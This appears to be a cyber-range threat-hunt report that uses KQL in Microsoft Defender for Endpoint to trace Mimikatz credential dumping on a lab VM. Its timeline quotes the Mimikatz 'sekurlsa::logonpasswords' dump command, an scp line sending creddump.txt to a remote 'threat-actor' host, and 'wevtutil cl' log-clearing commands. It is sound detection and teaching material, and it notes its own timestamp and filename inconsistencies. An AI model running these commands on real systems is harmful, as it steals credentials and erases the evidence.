# Threat Hunt Report (Credential Dumping with Mimikatz)
**Simulated enterprise investigation | Microsoft Defender for Endpoint**

> Scope: authorized cyber-range exercise. Findings reflect the original recorded telemetry.

## Executive Summary

This investigation examined suspected credential access on a Windows endpoint in an authorized cyber range. I used Microsoft Defender for Endpoint and KQL.

The telemetry shows these events:

- The user downloaded Mimikatz and renamed the executable to `mimi64.exe`.
- A Mimikatz command referred to a credential output file.
- The user tried to copy that file to another host, and the recorded connection failed.
- The user ran commands to clear three event logs, and the PowerShell command history was deleted.

The evidence does not show that credential extraction, data exfiltration or log clearing was successful. The recorded execution time is also before the download and rename times. More source telemetry is necessary to find how these events relate.

## Environment and Tools
- Windows 10 Virtual Machines (Microsoft Azure)
- EDR Platform: Microsoft Defender for Endpoint
- Kusto Query Language (KQL)

## Scenario
During a routine security review, the SOC team received indicators that Mimikatz had been downloaded and executed in the environment. Potential use of Mimikatz poses a significant threat, as it can extract credentials from memory (LSASS), leading to privilege escalation and lateral movement across the domain. Additionally, suspicious commands have been run that would indicate that an individual is attempting to cover their tracks. The goal is to detect and determine the intention behind any Mimikatz usage. Report any findings to management.

---

### Investigation Plan
- **Check `DeviceFileEvents`** for any Mimikatz related events
- **Check `DeviceProcessEvents`** for any signs of Mimikatz installation / execution, or exfiltration related commands.
- **Check `DeviceNetworkEvents`** for any signs of outbound connections to remote hosts that may be used for exfiltration purposes.

---

## Investigation Findings

### 1. Searched the `DeviceFileEvents` table for Mimikatz

Searched for any instances of Mimikatz being downloaded onto the device, and discovered that at `2025-03-01T22:37:51.0340907Z` the user "cmh-cyber" had initiated the download of "mimikatz-main.zip". At `2025-03-02T00:30:51.3210787Z` the "mimikatz-main.zip" file was extracted into `C:\Users\cmh-cyber\AppData\Local\Temp`. File telemetry records the rename of "mimikatz.exe" to "mimi64.exe" at `2025-03-02T00:31:13.4321249Z` consistent with possible filename-based evasion.

**Query used to locate event:**

```kql
DeviceFileEvents
| where DeviceName == "cmh-cyber-vm"
| where FileName contains "mimi"
| project Timestamp, DeviceName, FileName, FolderPath, ActionType, InitiatingProcessAccountName
```

<img width="1258" alt="CleanShot 2025-03-01 at 19 52 34@2x" src="https://github.com/user-attachments/assets/66a5461b-3699-45b3-90a3-e0f162093e05" />

<img width="1253" alt="CleanShot 2025-03-01 at 19 53 41@2x" src="https://github.com/user-attachments/assets/41a64901-980f-4505-83c6-1b5be772b280" />

---

### 2. Searched the `DeviceProcessEvents` Table for Mimikatz execution

Searched within the `FileName` field for a value equal to the obfuscated Mimikatz executable "mimi64.exe" and within the `ProcessCommandLine` field for values containing commonly used Mimikatz command options such as "sekurlsa::logonpasswords" and "privilege::debug". At `2025-02-27T18:00:34.050118Z`, the original report records a process event associated with Mimikatz under the account `cmh-cyber`. This timestamp precedes the later download and rename events. Their relationship requires verification; process execution alone does not establish successful credential extraction.

**Query used to locate events:**

```kql
DeviceProcessEvents
| where DeviceName == "cmh-cyber-vm"
| where FileName == "mimi64.exe" and ProcessCommandLine has_any ("mimi64.exe", "sekurlsa::logonpasswords", "privilege::debug")
| project Timestamp, DeviceName, AccountName, FileName, ProcessCommandLine, ActionType
```

<img width="1255" alt="CleanShot 2025-03-01 at 19 57 38@2x" src="https://github.com/user-attachments/assets/6c4f9413-331d-47aa-bcfd-0faa54a4e4f7" />

---

### 3. Searched the `DeviceProcessEvents` Table for exfiltration activity

Searched for any potential exfiltration activity within the `ProcessCommandLine` field by suspected keywords and file extension types. At `2025-03-02T01:43:25.6836023Z`, an attempt was made to securely copy (scp) a file named "creddump.txt" to a remote host at `192.168.0.1` made by user "cmh-cyber".

**Query used to locate events:**

```kql
DeviceProcessEvents
| where DeviceName == "cmh-cyber-vm"
| where ProcessCommandLine has_any ("cred", "dump", ".txt", ".log")
| project Timestamp, DeviceName, InitiatingProcessAccountName, ProcessCommandLine
```

<img width="1258" alt="CleanShot 2025-03-01 at 20 21 49@2x" src="https://github.com/user-attachments/assets/b824acfe-424a-4027-8d90-e085e6921e13" />

---

### 4. Searched the `DeviceNetworkEvents` Table for exfiltration activity

Searched for network activity at `2025-03-02T01:43:25.6836023Z` to determine the result of the secure copy attempt that was made, and identified a failed connection to that destination. This establishes the outcome of the observed connection, not the absence of other transfers.

**Query used to locate event:**

```kql
DeviceNetworkEvents
| where DeviceName == "cmh-cyber-vm"
| where RemoteIP == "192.168.0.1"
| project Timestamp, DeviceName, ActionType, RemoteIP, RemotePort
```

<img width="1262" alt="CleanShot 2025-03-08 at 08 27 33@2x" src="https://github.com/user-attachments/assets/17eef2c5-99f6-421e-8057-1f9a275742cc" />

---

### 5. Searched `DeviceProcessEvents` for any post-exfiltration activity

Searched the `ProcessCommandLine` field for possible anti-forensic activity after `2025-03-02T01:43:25.6836023Z`. Starting at `2025-03-02T01:44:39.019939Z`, process telemetry shows that the user "cmh-cyber" ran three wevtutil commands referencing the Application, Security and System logs, respectively. Successful log clearing requires separate corroboration.

***Query used to locate events:***

```kql
DeviceProcessEvents
| where DeviceName == "cmh-cyber-vm"
| where Timestamp >= datetime('2025-03-02T01:43:25.6836023Z')
| project Timestamp, DeviceName, AccountName, ProcessCommandLine
```

<img width="1260" alt="CleanShot 2025-03-02 at 12 52 15@2x" src="https://github.com/user-attachments/assets/40d92b2a-df74-4d5e-adda-a16ba7f8b404" />

---

### 6. Searched `DeviceFileEvents` for further post-exfiltration activity

Searched for any evidence of file deletion after `2025-03-02T01:43:25.6836023Z`. At `2025-03-02T01:44:28.1926134Z`, the file `ConsoleHost_history.txt` (which logs PowerShell command history on a per-user basis) was deleted by user "cmh-cyber", which is consistent with possible removal of command-history evidence.

**Query used to locate events:**

```kql
DeviceFileEvents
| where DeviceName == "cmh-cyber-vm"
| where Timestamp >= datetime('2025-03-02T01:43:25.6836023Z')
| where FileName has_any (".txt")
| where ActionType == "FileDeleted"
| project Timestamp, DeviceName, FileName, ActionType
```

<img width="1001" alt="CleanShot 2025-03-02 at 13 43 07@2x" src="https://github.com/user-attachments/assets/364849ef-2fdf-4206-a8bc-7433b2c08145" />

---

## Recorded events (UTC)

The original execution timestamp is retained. It predates the reported download and rename, so a continuous sequence cannot be established without reviewing the source events. The narrative also uses both `mimikatz-main.zip` and `mimikatz-master.zip`; verify the original filename before treating either as a confirmed indicator.

### 1. Process Execution - Mimikatz Execution
- **Timestamp:** `2025-02-27T18:00:34.050118Z`
- **Event:** The user "cmh-cyber" was associated with execution of `mimi64.exe`; the command referenced a credential-dump operation and output file. Successful extraction is unverified
- **Action:** Process execution detected.
- **Command:** `mimi64.exe "privilege::debug" "sekurlsa::logonpasswords" "exit" > C:\Users\<User>\AppData\Local\Temp\creddump.txt`
- **File Path:** `C:\Users\cmh-cyber\AppData\Local\Temp\creddump.txt`
  
### 2. File Download - Mimikatz Installer
- **Timestamp:** `2025-03-01T22:37:51.0340907Z`
- **Event:** The user "cmh-cyber" downloaded a file named "mimikatz-master.zip" to the Downloads folder.
- **Action:** File download detected.
- **File Path:** `C:\Users\cmh-cyber\Downloads\mimikatz-master.zip`
  
### 3. File Creation - Mimikatz Executable Extraction and Rename
- **Timestamp:**
  - `2025-03-02T00:30:51.3210787Z` - `Mimikatz` extracted.
  - `2025-03-02T00:31:13.4321249Z` - `mimikatz.exe` renamed to `mimi64.exe`
- **Event:** The user "cmh-cyber" extracted a file named "mimikatz-master.zip" to `C:\Users\cmh-cyber\AppData\Local\Temp`, and the executable mimikatz.exe was renamed to mimi64.exe.
- **Action:** File creation detected.
- **File Path:** `C:\Users\cmh-cyber\AppData\Local\Temp\mimikatz\x64\mimi64.exe`
  
### 4. Data Exfiltration - Secure Copy to Remote Host
- **Timestamp:** `2025-03-02T01:43:25.6836023Z`
- **Event:** The user "cmh-cyber" attempted to secure copy the file "creddump.txt" to a remote host located at "192.168.0.1", but the connection is determined to have failed.
- **Action:** Connection failed.
- **Command:** `scp C:\Users\cmh-cyber\AppData\Local\Temp\creddump.txt threat-actor@192.168.0.1:/home/threat-actor`

### 5. Anti-Forensics - Removal of Logs
- **Timestamps:**
  - `2025-03-02T01:44:28.1926195Z` - `ConsoleHost_history.txt` removed.
  - `2025-03-02T01:44:39.019939Z` - `Application` log clearing command recorded.
  - `2025-03-02T01:44:47.4380341Z` - `Security` log clearing command recorded.
  - `2025-03-02T01:44:55.9288889Z` - `System` log clearing command recorded.
- **Event:** The user "cmh-cyber" showed behavior consistent with anti-forensics through a sequence of "wevtutil cl ..." commands and the removal of "ConsoleHost_history.txt".
- **Action:** Log-clearing commands and console history deletion recorded.
- **Commands:**
  - `wevtutil cl Application`
  - `wevtutil cl Security`
  - `wevtutil cl System`

---

## Summary

The recorded telemetry supports suspicious Mimikatz-related file and process activity on `cmh-cyber-vm`, including a renamed executable, a command consistent with attempted credential access, a failed transfer connection, and subsequent log-clearing commands and PowerShell history deletion.

The execution timestamp predates the recorded download, so a single continuous attack sequence cannot be established without checking the original event records. Successful credential extraction and any other data transfers are not confirmed by the documented queries. The final disposition of the executable remains unknown.

## Response

The original exercise records endpoint isolation and notification of the user's manager. These are lab-context response actions, not verified production incident actions. Whether isolation was performed or represented a simulated response is not established by the supporting documentation.

Recommended follow-up: validate the event chronology; corroborate credential access and transfer outcomes; verify log-clearing results and check for residual artifacts. These are recommendations, not additional steps performed in the original investigation.
---

## Created By:
- **Author Name**: Clay Hickman
- **Author Contact**: https://www.linkedin.com/in/clay-hickman
- **Date**: February 28, 2025 (original recorded date; predates some documented events and requires verification)

---

## Related scenario

[Threat event and investigative plan](./threat-event%28mimikatz%29.md)

---

## Revision History:
| **Version** | **Changes**                   | **Date**         | **Modified By**   |
|-------------|-------------------------------|------------------|-------------------|
| 1.0         | Initial draft                  | `February  28, 2025`  | `Clay Hickman`

*Editorial revision (November 27, 2026): AI-assisted clarification of scope, evidence and presentation. Original lab work, query examples and recorded evidence remain attributable to the author; no new telemetry was collected or queries re-run.*
